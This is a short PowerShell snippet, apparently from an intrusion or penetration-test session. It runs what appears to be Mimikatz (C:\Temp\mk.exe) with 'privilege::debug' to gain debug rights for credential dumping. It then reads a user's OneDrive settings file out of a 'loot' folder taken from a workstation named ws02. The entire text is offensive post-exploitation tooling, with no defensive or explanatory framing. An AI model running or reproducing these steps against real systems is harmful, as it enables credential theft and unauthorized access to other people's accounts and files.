$ErrorActionPreference='Continue'
"MK=" + (Get-Item C:\Temp\mk.exe).Length
& C:\Temp\mk.exe "privilege::debug" "exit" 2>&1 | Out-String
"=== RC=" + $LASTEXITCODE
"=== INI"; Get-Content C:\Temp\loot\ws02\C__Users_a.berg_AppData_Local_Microsoft_OneDrive_settings\Personal\global.ini -EA 0
